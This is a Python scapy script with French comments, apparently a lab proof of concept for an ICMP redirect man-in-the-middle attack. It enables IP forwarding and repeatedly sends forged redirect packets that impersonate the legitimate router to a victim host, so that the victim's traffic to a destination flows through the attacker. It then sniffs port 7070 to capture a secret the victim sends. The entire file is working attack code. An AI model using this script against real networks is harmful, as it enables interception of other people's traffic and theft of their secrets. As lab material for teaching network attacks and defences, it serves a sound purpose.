#!/usr/bin/env python3
# Preuve de bout en bout, executee DANS le conteneur malicious-router (10.9.0.111).
# Envoie des messages ICMP redirect usurpant le routeur legitime (10.9.0.11) a la
# victime (10.9.0.5) pour qu'elle route 192.168.60.5 via NOUS, puis capture le
# secret que le bot de la victime envoie a 192.168.60.5. Imprime "CAPTURED:<secret>".
import sys
import threading
import time

from scapy.all import ICMP, IP, Raw, send, sniff

VICTIM = "10.9.0.5"
DEST = "192.168.60.5"
REAL_GW = "10.9.0.11"
MAL_GW = "10.9.0.111"
PORT = 7070

# On relaie reellement (ip_forward=1) pour que la connexion victime->dest aboutisse,
# et on n'emet pas nos propres redirects (sinon on annulerait l'attaque).
for knob, val in (("/proc/sys/net/ipv4/ip_forward", "1"),
                  ("/proc/sys/net/ipv4/conf/all/send_redirects", "0"),
                  ("/proc/sys/net/ipv4/conf/eth0/send_redirects", "0")):
    try:
        with open(knob, "w") as fh:
            fh.write(val)
    except OSError:
        pass

stop = False


def redirect():
    # type=5 (redirect), code=1 (redirect pour l'hote). gw = routeur malveillant.
    # Le paquet encapsule ip2 doit ressembler au trafic qui a declenche la redirection.
    # Paquet encapsule ICMP (comme le ping de la victime) : traite par le noyau
    # sans socket. Envoi en L3 (pas de spoof MAC, qui empoisonnerait le bridge).
    pkt = IP(src=REAL_GW, dst=VICTIM) / ICMP(type=5, code=1, gw=MAL_GW) / \
        IP(src=VICTIM, dst=DEST) / ICMP()
    while not stop:
        send(pkt, verbose=0)
        time.sleep(0.5)


threading.Thread(target=redirect, daemon=True).start()
time.sleep(2)

found = {}


def grab(pkt):
    if pkt.haslayer(Raw):
        data = bytes(pkt[Raw].load)
        if b"icmp-mitm-secret:" in data:
            found["flag"] = data.split(b"icmp-mitm-secret:")[1].split(b"\n")[0].decode(errors="replace")


sniff(iface="eth0",
      filter="tcp port %d and src host %s and dst host %s" % (PORT, VICTIM, DEST),
      prn=grab, stop_filter=lambda p: "flag" in found, timeout=25)
stop = True
time.sleep(0.2)
print("CAPTURED:" + found.get("flag", ""))
sys.exit(0 if "flag" in found else 1)
